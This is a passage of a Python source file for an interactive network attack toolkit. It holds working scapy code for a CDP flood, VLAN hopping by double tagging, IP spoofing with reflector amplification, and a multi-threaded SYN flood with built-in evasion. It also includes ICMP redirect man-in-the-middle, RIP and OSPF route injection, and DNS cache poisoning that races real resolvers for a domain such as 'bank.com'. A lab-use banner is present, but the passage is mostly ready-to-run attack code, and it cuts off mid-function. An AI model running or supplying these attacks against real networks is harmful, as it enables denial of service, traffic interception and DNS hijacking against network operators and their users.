                         b'\x00\x00\x00\x28')                  # Router+Switch
        tlvs += _cdp_tlv(0x0005, software.encode())            # Software version
        tlvs += _cdp_tlv(0x0006, platform.encode())            # Platform
        tlvs += _cdp_tlv(0x000b,                               # VTPD domain
                         b"corp\x00")
        tlvs += _cdp_tlv(0x000c,                               # Native VLAN
                         struct.pack("!H", random.randint(1, 4094)))
        tlvs += _cdp_tlv(0x0012,                               # Trust bitmap
                         b'\x00')

        cdp_hdr = struct.pack("!BBH", version_id, 180, 0)      # version, TTL, checksum=0
        cdp_payload = cdp_hdr + tlvs
        # Fix checksum
        cksum = _cdp_checksum(cdp_payload)
        cdp_payload = cdp_payload[:2] + struct.pack("!H", cksum) + cdp_payload[4:]

        # Ethernet frame: Dot3 (length field) + LLC SNAP + CDP
        frame_payload = CDP_SNAP + cdp_payload
        eth = (Ether(dst=CDP_MCAST, src=src_mac, type=len(frame_payload)) /
               Raw(load=frame_payload))
        return eth

    stop_cdp = threading.Event()
    sent = [0]
    interval = 1.0 / max(rate, 1)

    print(f"\n  [✓] CDP flood running on {lan} — Ctrl+C to stop\n")

    try:
        n = 0
        while not stop_cdp.is_set():
            if count > 0 and n >= count:
                break
            src_mac = "02:" + ":".join(f"{random.randint(0,255):02x}" for _ in range(5))
            pkt = make_cdp_frame(src_mac)
            sendp(pkt, iface=lan, verbose=False)
            sent[0] += 1
            n += 1
            print(f"\r  CDP frames: {sent[0]:>8}  |  "
                  f"{datetime.now().strftime('%H:%M:%S')}   ", end="", flush=True)
            time.sleep(interval)
    except KeyboardInterrupt:
        pass
    finally:
        stop_cdp.set()
    print(f"\n\n  [✓] CDP flood stopped. Frames sent: {sent[0]}")
    press_enter()


# ── [30] VLAN HOPPING ─────────────────────────────────────────────────────────
# IEEE 802.1Q double-tagging attack to escape VLAN boundary.
#
# Normal 802.1Q: switch strips the outer tag, forwards on inner VLAN.
# Attack: craft frames with TWO 802.1Q tags:
#   • Outer tag = native VLAN of the trunk port (e.g. VLAN 1)
#   • Inner tag = target VLAN (e.g. VLAN 100 — finance, admin, etc.)
#
# When the frame hits the trunk port:
#   1. Ingress switch strips outer tag (matches native VLAN — no filtering)
#   2. Forwards the still-tagged frame onto the trunk
#   3. Egress switch reads inner tag → delivers to target VLAN
#
# Limitation: one-way only (return traffic won't reach us without ARP tricks).
# Best combined with ARP spoofing on the target VLAN.

def yersinia_vlan_hop(iface=None):
    _yersinia_header("802.1Q VLAN HOPPING — DOUBLE-TAG ESCAPE")
    print(f"  Attack: double-tagged frames to escape VLAN boundary")
    print(f"  Effect: send traffic into any VLAN from access port\n")
    print(f"  Requirements:")
    print(f"    • Your port must be on the native VLAN of the trunk")
    print(f"    • Native VLAN must NOT have 802.1Q tag stripping disabled\n")

    if not HAS_L2:
        print("  [!] scapy L2 layers not available.")
        press_enter(); return

    try:
        from scapy.all import Dot1Q
    except ImportError:
        print("  [!] Dot1Q not available in this scapy version.")
        press_enter(); return

    lan = iface or _lan_iface_prompt()
    our_mac = run(f"cat /sys/class/net/{lan}/address").stdout.strip() or "02:aa:bb:cc:dd:ee"

    native_vlan = safe_int("  Native VLAN (outer tag, your access VLAN) [default=1]: ", default=1)
    target_vlan = safe_int("  Target VLAN (inner tag, VLAN to escape into) [default=100]: ", default=100)
    dst_mac     = safe_input("  Destination MAC in target VLAN [default=ff:ff:ff:ff:ff:ff]: ").strip() or "ff:ff:ff:ff:ff:ff"
    dst_ip      = safe_input("  Destination IP to probe [default=192.168.100.1]: ").strip() or "192.168.100.1"
    count       = safe_int("  Packets to send [default=100]: ", default=100)
    payload_str = safe_input("  Payload string [default=VLAN-HOP-TEST]: ").strip() or "VLAN-HOP-TEST"

    print(f"\n  Config:")
    print(f"  Outer tag (native) : VLAN {native_vlan}")
    print(f"  Inner tag (target) : VLAN {target_vlan}")
    print(f"  Destination MAC    : {dst_mac}")
    print(f"  Probe IP           : {dst_ip}")

    if safe_input("\n  Launch VLAN hop? [y/N]: ").strip().lower() != "y":
        return

    # Build double-tagged frame
    # Outer 802.1Q (native VLAN) → inner 802.1Q (target VLAN) → payload
    from scapy.all import Dot1Q, ICMP

    def make_hop_pkt(seq: int):
        pkt = (Ether(src=our_mac, dst=dst_mac) /
               Dot1Q(vlan=native_vlan) /        # outer tag — stripped at trunk ingress
               Dot1Q(vlan=target_vlan) /        # inner tag — forwarded into target VLAN
               IP(src="10.0.0.1", dst=dst_ip) /
               ICMP(seq=seq) /
               Raw(load=payload_str.encode()))
        return pkt

    sent = 0
    print(f"\n  [✓] Sending {count} double-tagged frames...\n")
    try:
        for i in range(count):
            pkt = make_hop_pkt(i)
            sendp(pkt, iface=lan, verbose=False)
            sent += 1
            print(f"\r  Frames sent: {sent:>6}/{count}  seq={i}   ", end="", flush=True)
            time.sleep(0.05)
    except KeyboardInterrupt:
        pass

    print(f"\n\n  [✓] VLAN hop complete. Frames sent: {sent}")
    print(f"  If switch is vulnerable, traffic reached VLAN {target_vlan}.")
    print(f"  Use Wireshark on another machine in VLAN {target_vlan} to confirm.")
    press_enter()


# ── Yersinia main menu ────────────────────────────────────────────────────────

def yersinia_menu(iface=None):
    while True:
        clear()
        print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
        print(f"  ║   YERSINIA — LAYER 2 ATTACK FRAMEWORK                        ║")
        print(f"  ╚══════════════════════════════════════════════════════════════╝\n")
        print(f"  NOTE: These attacks target the WIRED LAN, not WiFi.\n")
        print(f"  [1]  STP Root Attack    — become root bridge → intercept all traffic")
        print(f"  [2]  DHCP Starvation    — exhaust pool + optional rogue DHCP server")
        print(f"  [3]  CDP Flood          — crash Cisco switches, poison NMS topology")
        print(f"  [4]  VLAN Hopping       — escape VLAN with double-tagged 802.1Q frames")
        print(f"  [0]  Back\n")

        ch = safe_input("  Choose: ").strip()
        if   ch == "1": yersinia_stp(iface)
        elif ch == "2": yersinia_dhcp(iface)
        elif ch == "3": yersinia_cdp(iface)
        elif ch == "4": yersinia_vlan_hop(iface)
        elif ch == "0": return



# ══════════════════════════════════════════════════════════════════════════════
#  NETATTACK — IP / NETWORK LAYER ATTACK FRAMEWORK
#  For authorized penetration testing and lab use only.
#
#  [28] IP Spoofing         — forge source IP on any packet type
#  [29] SYN Flood           — exhaust TCP connection table on target
#  [30] ICMP Redirect       — poison host routing table via ICMP type 5
#  [31] Routing Protocol    — RIP v1/v2 injection, OSPF hello spoof
#  [32] DNS Poisoning       — spoof DNS responses, cache poison, NXDomain flood
#  [33] Fragmentation       — Teardrop, overlapping fragments, tiny fragment attacks
# ══════════════════════════════════════════════════════════════════════════════

try:
    from scapy.all import (
        IP, TCP, UDP, ICMP, DNS, DNSQR, DNSRR,
        fragment, IPerror, UDPerror, TCPerror,
        RIP, RIPEntry, Ether
    )
    HAS_NET = True
except ImportError:
    try:
        from scapy.all import IP, TCP, UDP, ICMP, DNS, DNSQR, DNSRR, fragment, Ether
        HAS_NET = True
    except ImportError:
        HAS_NET = False

import ipaddress


def _netattack_header(title):
    clear()
    print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   NETATTACK — {title:<47}║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\n")


def _get_default_iface_and_ip():
    """Return (iface, local_ip, gateway_ip) from routing table."""
    iface  = run("ip route | awk '/default/{print $5}' | head -1").stdout.strip() or "eth0"
    loc_ip = run(f"ip addr show {iface} | grep 'inet ' | awk '{{print $2}}' | cut -d/ -f1 | head -1").stdout.strip() or "10.0.0.1"
    gw_ip  = run("ip route | awk '/default/{print $3}' | head -1").stdout.strip() or "10.0.0.1"
    return iface, loc_ip, gw_ip


def _iface_mac(iface: str) -> str:
    """
    Safely read MAC from any interface, including monitor interfaces.
    Never crashes — always returns a valid MAC string.
    """
    # Try /sys — works even on wlp4s0mon
    for try_iface in [iface, iface.replace("mon", ""), iface + "mon"]:
        path = f"/sys/class/net/{try_iface}/address"
        try:
            with open(path) as f:
                mac = f.read().strip()
            if mac and len(mac) == 17:
                return mac
        except Exception:
            pass
    # Try ip link
    r = run(f"ip link show {iface} 2>/dev/null | grep ether | awk '{{print $2}}'")  # noqa
    mac = r.stdout.strip()
    if mac and len(mac) == 17:
        return mac
    # Fallback: locally administered random MAC
    octets = [random.randint(0, 255) for _ in range(6)]
    octets[0] = (octets[0] & 0xFE) | 0x02
    return ":".join(f"{o:02x}" for o in octets)


def _enable_ip_forward(enable: bool):
    val = "1" if enable else "0"
    run(f"echo {val} > /proc/sys/net/ipv4/ip_forward")


# ── [28] IP SPOOFING ─────────────────────────────────────────────────────────
# Forge the source IP field on outbound packets.
# Scapy bypasses the kernel TCP/IP stack entirely — we build raw frames
# and inject them via a raw socket (L3) or Ethernet socket (L2).
#
# Modes:
#   • Single spoof   — one specific fake source IP
#   • Random spoof   — different random global IP per packet (amplification sim)
#   • Subnet spoof   — rotate through a specific subnet range
#   • Reflector test — send spoofed packets to open UDP/DNS resolvers
#                      to test amplification potential (DRDoS simulation)
#
# Packet types: ICMP echo, UDP, TCP SYN, custom payload

def netattack_ip_spoof(iface=None):
    _netattack_header("IP SPOOFING")
    print(f"  Forge source IP on any packet type.")
    print(f"  Uses raw socket — bypasses kernel stack entirely.\n")

    if not HAS_NET:
        print("  [!] scapy not available."); press_enter(); return

    def_iface, def_local, def_gw = _get_default_iface_and_ip()
    iface = iface or safe_input(f"  Interface [{def_iface}]: ").strip() or def_iface

    target_ip  = safe_input("  Target IP (destination): ").strip()
    target_port = safe_int("  Target port (for TCP/UDP, 0=ICMP) [default=80]: ", default=80)
    if not target_ip:
        print("  [!] Target IP required."); press_enter(); return

    print(f"\n  Source IP mode:")
    print(f"  [1] Single fixed spoof IP")
    print(f"  [2] Random global IP per packet")
    print(f"  [3] Rotate through subnet")
    print(f"  [4] Reflector/amplification test (spoofed target → open resolvers)")
    mode = safe_input("  Mode [1-4, default=1]: ").strip() or "1"

    spoof_ip    = ""
    subnet_ips  = []
    reflectors  = []

    if mode == "1":
        spoof_ip = safe_input("  Fake source IP: ").strip()
        if not spoof_ip:
            print("  [!] Source IP required."); press_enter(); return
    elif mode == "3":
        subnet_str = safe_input("  Subnet (e.g. 10.0.0.0/24): ").strip()
        try:
            subnet_ips = [str(ip) for ip in ipaddress.IPv4Network(subnet_str, strict=False).hosts()]
        except Exception as e:
            print(f"  [!] Invalid subnet: {e}"); press_enter(); return
    elif mode == "4":
        raw = safe_input("  Reflector IPs (comma-sep, or Enter for demo list): ").strip()
        if raw:
            reflectors = [r.strip() for r in raw.split(",") if r.strip()]
        else:
            reflectors = ["8.8.8.8", "8.8.4.4", "1.1.1.1", "9.9.9.9"]
        print(f"  [*] Will test {len(reflectors)} reflectors")

    print(f"\n  Packet type:")
    print(f"  [1] ICMP Echo Request")
    print(f"  [2] TCP SYN")
    print(f"  [3] UDP")
    pkt_type = safe_input("  Type [1-3, default=1]: ").strip() or "1"

    count    = safe_int("  Packets to send [default=100]: ", default=100)
    rate     = safe_int("  Packets per second [default=10]: ", default=10)
    interval = 1.0 / max(rate, 1)

    if safe_input("\n  Launch IP spoof? [y/N]: ").strip().lower() != "y":
        return

    def random_global_ip():
        while True:
            ip = ".".join(str(random.randint(1, 254)) for _ in range(4))
            try:
                a = ipaddress.IPv4Address(ip)
                if a.is_global and not a.is_multicast:
                    return ip
            except Exception:
                pass

    def build_pkt(src_ip, dst_ip, seq=0):
        ip_layer = IP(src=src_ip, dst=dst_ip)
        if pkt_type == "2":
            return ip_layer / TCP(sport=random.randint(1024,65535),
                                  dport=target_port, flags="S",
                                  seq=random.randint(0, 2**32-1))
        elif pkt_type == "3":
            return ip_layer / UDP(sport=random.randint(1024,65535),
                                  dport=target_port) / Raw(load=b"SPOOF")
        else:
            return ip_layer / ICMP(type=8, code=0, seq=seq) / Raw(load=b"SPOOF-TEST")

    sent = 0
    print(f"\n  [✓] Sending spoofed packets — Ctrl+C to stop\n")
    try:
        ip_pool_idx = [0]
        for i in range(count):
            # Determine source IP
            if mode == "1":
                src = spoof_ip
                dst = target_ip
            elif mode == "2":
                src = random_global_ip()
                dst = target_ip
            elif mode == "3":
                src = subnet_ips[ip_pool_idx[0] % len(subnet_ips)]
                ip_pool_idx[0] += 1
                dst = target_ip
            else:  # mode 4 reflector
                src = target_ip   # spoof TARGET as source → reflector replies to target
                dst = reflectors[i % len(reflectors)]

            pkt = build_pkt(src, dst, seq=i)
            send(pkt, verbose=False) if False else sendp(
                Ether(dst="ff:ff:ff:ff:ff:ff", src=_iface_mac(iface)) / pkt,
                iface=iface, verbose=False
            )
            sent += 1
            src_disp = src[:15]
            print(f"\r  [{sent:>6}/{count}]  {src_disp:<15} → {dst:<15}  seq={i:<6}",
                  end="", flush=True)
            time.sleep(interval)
    except KeyboardInterrupt:
        pass

    print(f"\n\n  [✓] Done. Packets sent: {sent}")
    press_enter()


# ── [29] SYN FLOOD ────────────────────────────────────────────────────────────
# Exhaust the target's TCP half-open connection table (backlog queue).
#
# Mechanism:
#   Each SYN packet causes the server to allocate a TCB (Transmission Control
#   Block), reply with SYN-ACK, and wait for the final ACK (half-open state).
#   With spoofed source IPs the ACK never arrives.
#   Linux default backlog = 128. With SYN cookies disabled, the table fills
#   in milliseconds at high rate → new legitimate connections get RST/dropped.
#
# Evasion built in:
#   • Randomised source IP per packet (no consistent attacker fingerprint)
#   • Randomised source port
#   • Randomised ISN (initial sequence number)
#   • Optional TTL jitter (harder for stateful IPS to correlate)
#   • Multi-threaded for high throughput on Intel 7260

def netattack_syn_flood(iface=None):
    _netattack_header("SYN FLOOD — TCP HALF-OPEN EXHAUSTION")
    print(f"  Exhaust target TCP backlog with spoofed SYN packets.")
    print(f"  Each packet allocates a TCB on target — never completed.\n")

    if not HAS_NET:
        print("  [!] scapy not available."); press_enter(); return

    def_iface, _, def_gw = _get_default_iface_and_ip()
    iface = iface or safe_input(f"  Interface [{def_iface}]: ").strip() or def_iface

    target_ip   = safe_input("  Target IP: ").strip()
    if not target_ip:
        print("  [!] Target IP required."); press_enter(); return

    target_port_str = safe_input("  Target port(s) [single or comma-sep, default=80]: ").strip() or "80"
    target_ports    = [int(p.strip()) for p in target_port_str.split(",") if p.strip().isdigit()]
    if not target_ports:
        target_ports = [80]

    threads_n = safe_int("  Sender threads [default=4]: ", default=4)
    rate      = safe_int("  Packets/sec per thread [default=500]: ", default=500)
    duration  = safe_int("  Duration seconds (0=infinite) [default=30]: ", default=30)
    ttl_jitter = safe_input("  Randomise TTL? [Y/n]: ").strip().lower() != "n"

    if safe_input(f"\n  SYN flood {target_ip}:{target_ports} for {duration}s? [y/N]: ").strip().lower() != "y":
        return

    stop_syn  = threading.Event()
    sent_lock = threading.Lock()
    sent_total = [0]
    interval   = 1.0 / max(rate, 1)

    # Pre-build Ethernet header for speed
    try:
        gw_mac = run(f"arp -n {def_gw} | awk '{{print $3}}' | grep ':'").stdout.strip()
        if not gw_mac or len(gw_mac) != 17:
            gw_mac = "ff:ff:ff:ff:ff:ff"
    except Exception:
        gw_mac = "ff:ff:ff:ff:ff:ff"

    def flood_thread():
        while not stop_syn.is_set():
            src_ip   = ".".join(str(random.randint(1, 254)) for _ in range(4))
            src_port = random.randint(1024, 65535)
            dst_port = random.choice(target_ports)
            seq      = random.randint(0, 2**32 - 1)
            ttl      = random.randint(32, 128) if ttl_jitter else 64

            pkt = (Ether(dst=gw_mac, src=_iface_mac(iface)) /
                   IP(src=src_ip, dst=target_ip, ttl=ttl) /
                   TCP(sport=src_port, dport=dst_port,
                       flags="S", seq=seq,
                       options=[("MSS", 1460)]))
            try:
                sendp(pkt, iface=iface, verbose=False)
                with sent_lock:
                    sent_total[0] += 1
            except Exception:
                pass
            time.sleep(interval)

    threads = [threading.Thread(target=flood_thread, daemon=True)
               for _ in range(threads_n)]
    for t in threads:
        t.start()

    print(f"\n  [✓] SYN flood running — {threads_n} threads — Ctrl+C or wait {duration}s\n")
    start = time.time()
    try:
        while not stop_syn.is_set():
            elapsed = time.time() - start
            if duration > 0 and elapsed >= duration:
                break
            with sent_lock:
                s = sent_total[0]
            rate_act = s / max(elapsed, 0.1)
            print(f"\r  Sent: {s:>10}  Rate: {rate_act:>8.0f}/s  "
                  f"Elapsed: {elapsed:>5.1f}s  Target: {target_ip}:{target_ports}   ",
                  end="", flush=True)
            time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        stop_syn.set()

    time.sleep(0.5)
    print(f"\n\n  [✓] SYN flood stopped. Total packets: {sent_total[0]}")
    press_enter()


# ── [30] ICMP REDIRECT ────────────────────────────────────────────────────────
# ICMP type 5 (Redirect) messages tell a host to use a different gateway
# for traffic to a specific destination.
#
# Normal use: router sends redirect to host when a better path exists.
# Attack: we forge a redirect FROM the real gateway TO the victim,
#         claiming our machine is a better route to the target network.
#
# Result: victim's kernel updates its routing cache entry:
#         traffic to [target_net] now goes through [our_ip] → MitM.
#
# Requirements:
#   • Source IP must be victim's current default gateway (spoofed)
#   • Our machine must have ip_forward enabled
#   • Victim kernel must accept ICMP redirects (accept_redirects=1)
#     — disabled by default on modern Linux but common on Windows/IoT
#
# After redirect is accepted, run ARP spoof + forward to complete MitM.

def netattack_icmp_redirect(iface=None):
    _netattack_header("ICMP REDIRECT — ROUTING TABLE POISON")
    print(f"  Forge ICMP type 5 from gateway → poison victim routing cache.")
    print(f"  Effect: victim sends traffic to us instead of real gateway.\n")
    print(f"  Requirements:")
    print(f"    • Victim must accept ICMP redirects (Windows/IoT: yes, Linux: usually no)")
    print(f"    • Run as root, ip_forward must be enabled on our machine\n")

    if not HAS_NET:
        print("  [!] scapy not available."); press_enter(); return

    def_iface, our_ip, real_gw = _get_default_iface_and_ip()
    iface = iface or safe_input(f"  Interface [{def_iface}]: ").strip() or def_iface

    victim_ip   = safe_input("  Victim IP: ").strip()
    gateway_ip  = safe_input(f"  Real gateway IP [{real_gw}]: ").strip() or real_gw
    our_redir   = safe_input(f"  Our IP (new gateway for victim) [{our_ip}]: ").strip() or our_ip
    target_net  = safe_input("  Target network to redirect (e.g. 8.8.8.8 or 0.0.0.0): ").strip() or "0.0.0.0"

    if not victim_ip:
        print("  [!] Victim IP required."); press_enter(); return

    print(f"\n  ICMP Redirect config:")
    print(f"  Victim   : {victim_ip}")
    print(f"  Forged from (gateway) : {gateway_ip}")
    print(f"  Redirect to (us)      : {our_redir}")
    print(f"  For traffic to        : {target_net}")

    count    = safe_int("  Redirects to send [default=50]: ", default=50)
    interval = safe_int("  Interval ms between packets [default=200]: ", default=200) / 1000.0
    enable_fwd = safe_input("  Enable ip_forward on this machine? [Y/n]: ").strip().lower() != "n"

    if safe_input("\n  Launch ICMP redirect attack? [y/N]: ").strip().lower() != "y":
        return

    if enable_fwd:
        _enable_ip_forward(True)
        print(f"  [✓] ip_forward enabled")

    # ICMP Redirect type 5, code 1 = redirect for host
    # Must be sent FROM the gateway's IP, TO the victim
    # The embedded IP header inside the ICMP payload must be a packet
    # the victim recently sent (we fabricate one to the target_net)
    def make_redirect():
        # Inner IP: fabricated packet victim supposedly sent to target
        inner_ip = (IP(src=victim_ip, dst=target_net) /
                    ICMP(type=8, code=0) / Raw(load=b"\x00" * 8))
        # Outer: ICMP redirect from gateway to victim
        pkt = (IP(src=gateway_ip, dst=victim_ip) /
               ICMP(type=5, code=1,              # Redirect for host
                    gw=our_redir) /              # New gateway = us
               inner_ip)
        return pkt

    sent = 0
    print(f"\n  [✓] Sending ICMP redirects — Ctrl+C to stop\n")
    try:
        for i in range(count):
            pkt = make_redirect()
            sendp(Ether(dst="ff:ff:ff:ff:ff:ff", src=_iface_mac(iface)) / pkt,
                  iface=iface, verbose=False)
            sent += 1
            print(f"\r  [{sent:>4}/{count}]  {gateway_ip} → {victim_ip}  "
                  f"gw={our_redir}  net={target_net}   ",
                  end="", flush=True)
            time.sleep(interval)
    except KeyboardInterrupt:
        pass

    print(f"\n\n  [✓] Redirects sent: {sent}")
    print(f"  Verify: on victim run 'ip route show cache' or 'netstat -rn'")
    if enable_fwd:
        _enable_ip_forward(True)
        print(f"  ip_forward remains enabled for traffic forwarding.")
    press_enter()


# ── [31] ROUTING PROTOCOL ATTACKS ────────────────────────────────────────────
# Inject false routing information into RIP and OSPF to redirect/blackhole traffic.
#
# RIP v1/v2 injection:
#   • RIP uses UDP port 520, multicast 224.0.0.9 (v2) or broadcast (v1)
#   • We inject a Response packet advertising a poisoned route
#   • Metric 1 = better than any real route → our route wins
#   • Metric 16 = infinity → blackhole (unreachable) attack
#   • No authentication in RIPv1, MD5 in RIPv2 (we can try null auth)
#
# OSPF Hello spoof:
#   • OSPF uses IP protocol 89, multicast 224.0.0.5
#   • We forge Hello packets claiming to be a router in the area
#   • Effect: disrupts DR/BDR election, can cause network reconvergence
#   • Full OSPF LSA injection requires the hello/DBD/LSR/LSU/LSACK sequence

def netattack_routing(iface=None):
    _netattack_header("ROUTING PROTOCOL ATTACKS — RIP / OSPF")
    print(f"  Inject false routes into RIP or OSPF routing domains.\n")

    if not HAS_NET:
        print("  [!] scapy not available."); press_enter(); return

    def_iface, our_ip, _ = _get_default_iface_and_ip()
    iface = iface or safe_input(f"  Interface [{def_iface}]: ").strip() or def_iface

    print(f"  Protocol:")
    print(f"  [1] RIPv1 — broadcast, no auth")
    print(f"  [2] RIPv2 — multicast 224.0.0.9, optional MD5")
    print(f"  [3] OSPF Hello spoof — disrupt DR/BDR election")
    proto = safe_input("  Protocol [1-3, default=1]: ").strip() or "1"

    if proto in ("1", "2"):
        # ── RIP injection ─────────────────────────────────────────────────────
        poison_net  = safe_input("  Network to advertise/poison (e.g. 10.0.0.0): ").strip() or "10.0.0.0"
        poison_mask = safe_input("  Subnet mask [default=255.255.255.0]: ").strip() or "255.255.255.0"
        next_hop    = safe_input(f"  Next hop (our IP) [{our_ip}]: ").strip() or our_ip
        metric_str  = safe_input("  Metric [1=best route, 16=blackhole, default=1]: ").strip() or "1"
        metric      = min(16, max(1, int(metric_str) if metric_str.isdigit() else 1))
        count       = safe_int("  Packets to send [default=10]: ", default=10)
        interval    = safe_int("  Interval ms [default=5000]: ", default=5000) / 1000.0

        rip_version = 1 if proto == "1" else 2
        dst_ip      = "255.255.255.255" if proto == "1" else "224.0.0.9"

        if safe_input(f"\n  Inject route {poison_net}/{poison_mask} metric={metric}? [y/N]: ").strip().lower() != "y":
            return

        def make_rip_response():
            # Build RIP Response manually for precision
            # RIP header: command(1)=2(response), version(1), zeros(2)
            # RIP entry: AFI(2)=2(IP), tag(2), IP(4), mask(4), nexthop(4), metric(4)
            hdr = struct.pack("!BBH", 2, rip_version, 0)
            net_bytes  = socket.inet_aton(poison_net)
            mask_bytes = socket.inet_aton(poison_mask)
            nh_bytes   = socket.inet_aton(next_hop)
            entry      = struct.pack("!HH", 2, 0) + net_bytes + mask_bytes + nh_bytes + struct.pack("!I", metric)
            payload    = hdr + entry

            pkt = (IP(src=our_ip, dst=dst_ip, ttl=1) /
                   UDP(sport=520, dport=520) /
                   Raw(load=payload))
            return pkt

        sent = 0
        print(f"\n  [✓] RIPv{rip_version} injection running — Ctrl+C to stop\n")
        try:
            for i in range(count):
                pkt = make_rip_response()
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff", src=_iface_mac(iface)) / pkt, iface=iface, verbose=False)
                sent += 1
                action = "BLACKHOLE" if metric == 16 else f"via {next_hop}"
                print(f"\r  [{sent:>4}/{count}]  RIPv{rip_version} → {dst_ip}  "
                      f"route={poison_net}/{poison_mask}  {action}  metric={metric}   ",
                      end="", flush=True)
                time.sleep(interval)
        except KeyboardInterrupt:
            pass
        print(f"\n\n  [✓] RIP injection done. Packets: {sent}")

    elif proto == "3":
        # ── OSPF Hello spoof ──────────────────────────────────────────────────
        router_id   = safe_input(f"  Spoofed router ID [{our_ip}]: ").strip() or our_ip
        area_id     = safe_input("  OSPF area [default=0.0.0.0]: ").strip() or "0.0.0.0"
        hello_int   = safe_int("  Hello interval seconds [default=10]: ", default=10)
        dead_int    = safe_int("  Dead interval seconds [default=40]: ", default=40)
        count       = safe_int("  Hellos to send [default=20]: ", default=20)

        OSPF_MCAST = "224.0.0.5"
        OSPF_PROTO = 89

        if safe_input(f"\n  Send OSPF hellos as router {router_id} in area {area_id}? [y/N]: ").strip().lower() != "y":
            return

        def ospf_checksum(data: bytes) -> int:
            if len(data) % 2:
                data += b'\x00'
            s = 0
            for i in range(0, len(data), 2):
                s += (data[i] << 8) | data[i+1]
            while s >> 16:
                s = (s & 0xFFFF) + (s >> 16)
            return ~s & 0xFFFF

        def make_ospf_hello():
            # OSPF common header: version(1)=2, type(1)=1(Hello), length(2),
            #   routerID(4), areaID(4), checksum(2), autype(2)=0, auth(8)=0
            router_bytes = socket.inet_aton(router_id)
            area_bytes   = socket.inet_aton(area_id)
            net_mask     = socket.inet_aton("255.255.255.0")
            dr_bytes     = socket.inet_aton("0.0.0.0")   # no DR yet

            # Hello body: netmask(4), hello_int(2), options(1)=0x02(E-bit),
            #   priority(1)=1, dead_int(4), DR(4), BDR(4), [neighbours...]
            hello_body = (net_mask +
                          struct.pack("!HBI", hello_int, 0x02, 1) +
                          struct.pack("!I", dead_int) +
                          dr_bytes + dr_bytes)

            # Full OSPF packet (without auth for simplicity)
            length = 24 + len(hello_body)  # 24 = OSPF header length
            ospf_hdr = (struct.pack("!BBH", 2, 1, length) +
                        router_bytes + area_bytes +
                        b'\x00\x00'   # checksum placeholder
                        b'\x00\x00'   # autype=0 (none)
                        b'\x00' * 8)  # auth data
            raw_ospf = ospf_hdr + hello_body
            # Fix checksum
            cksum = ospf_checksum(raw_ospf)
            raw_ospf = raw_ospf[:12] + struct.pack("!H", cksum) + raw_ospf[14:]

            pkt = (IP(src=our_ip, dst=OSPF_MCAST,
                      proto=OSPF_PROTO, ttl=1) /
                   Raw(load=raw_ospf))
            return pkt

        sent = 0
        print(f"\n  [✓] OSPF Hello flood — Ctrl+C to stop\n")
        try:
            for i in range(count):
                pkt = make_ospf_hello()
                sendp(Ether(dst="01:00:5e:00:00:05", src=_iface_mac(iface)) / pkt,
                      iface=iface, verbose=False)
                sent += 1
                print(f"\r  [{sent:>4}/{count}]  OSPF Hello  routerID={router_id}  "
                      f"area={area_id}  hello={hello_int}s   ",
                      end="", flush=True)
                time.sleep(hello_int)
        except KeyboardInterrupt:
            pass
        print(f"\n\n  [✓] OSPF Hello spoof done. Packets: {sent}")

    press_enter()


# ── [32] DNS POISONING ────────────────────────────────────────────────────────
# Three DNS attack modes:
#
# Mode 1 — Response Race (Cache Poison):
#   Sniff DNS queries from the victim/resolver, then inject a spoofed
#   response BEFORE the real DNS server replies. The resolver caches our
#   fake answer. All clients using that resolver get our IP.
#   Requires: be on same segment as resolver, or MITM position.
#
# Mode 2 — NXDomain Flood:
#   Flood a DNS server with random subdomain queries.
#   If the server is authoritative, it must look up each one.
#   Effect: CPU exhaustion on resolver, legitimate query latency spikes.
#
# Mode 3 — DNS Amplification Probe:
#   Send ANY/TXT queries spoofing victim IP to open resolvers.
#   Response (often 50-100x larger) goes to victim — DRDoS vector.
#   For measurement/testing of open resolver amplification factor.

def netattack_dns_poison(iface=None):
    _netattack_header("DNS POISONING — CACHE POISON / NXDOMAIN / AMPLIFICATION")
    print(f"  Three modes: race-condition cache poison, NXDomain flood,")
    print(f"  or amplification factor probe.\n")

    if not HAS_NET:
        print("  [!] scapy not available."); press_enter(); return

    def_iface, our_ip, _ = _get_default_iface_and_ip()
    iface = iface or safe_input(f"  Interface [{def_iface}]: ").strip() or def_iface

    print(f"  Mode:")
    print(f"  [1] Response race — sniff queries, inject poisoned answers")
    print(f"  [2] NXDomain flood — random subdomains → resolver CPU exhaustion")
    print(f"  [3] Amplification probe — measure open resolver amplification factor")
    mode = safe_input("  Mode [1-3, default=1]: ").strip() or "1"

    if mode == "1":
        # ── Cache poison via response race ────────────────────────────────────
        target_domain = safe_input("  Domain to poison (e.g. bank.com): ").strip() or "example.com"
        fake_ip       = safe_input("  Fake IP to return for that domain: ").strip() or our_ip
        resolver_ip   = safe_input("  Resolver IP to watch (victim's DNS server): ").strip()
        dns_server_ip = safe_input("  Real DNS server IP (to spoof FROM) [default=8.8.8.8]: ").strip() or "8.8.8.8"
        ttl_val       = safe_int("  Poisoned record TTL seconds [default=86400]: ", default=86400)

        if not resolver_ip:
            print("  [!] Resolver IP required."); press_enter(); return

        if safe_input(f"\n  Race DNS for '{target_domain}' → {fake_ip}? [y/N]: ").strip().lower() != "y":
            return

        poisoned = [0]
        stop_dns  = threading.Event()

        def inject_response(query_pkt):
            """
            Called when we see a DNS query for our target domain.
            Immediately inject a spoofed response before the real server replies.
            """
            if not (query_pkt.haslayer(DNS) and query_pkt[DNS].qr == 0):
                return
            q = query_pkt[DNS].qd
            if not q:
                return
            qname = q.qname.decode("utf-8", errors="replace").rstrip(".")
            if target_domain.lower() not in qname.lower():
                return

            txid    = query_pkt[DNS].id
            src_ip  = query_pkt[IP].src
            src_port = query_pkt[UDP].sport

            # Build spoofed response: from dns_server → to resolver
            resp = (IP(src=dns_server_ip, dst=resolver_ip) /
                    UDP(sport=53, dport=src_port) /
                    DNS(id=txid, qr=1, aa=1, rd=1, ra=1,
                        qd=DNSQR(qname=q.qname),
                        an=DNSRR(rrname=q.qname, type="A",
                                 ttl=ttl_val, rdata=fake_ip)))

            # Send multiple copies to win the race
            for _ in range(5):
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / resp,
                      iface=iface, verbose=False)
            poisoned[0] += 1
            print(f"\n  [★] INJECTED: {qname} → {fake_ip}  (txid={txid})")

        print(f"\n  [✓] Sniffing for DNS queries to {target_domain} on {iface}...")
        print(f"  [*] Will inject poisoned response immediately on detection")
        print(f"  Ctrl+C to stop\n")

        try:
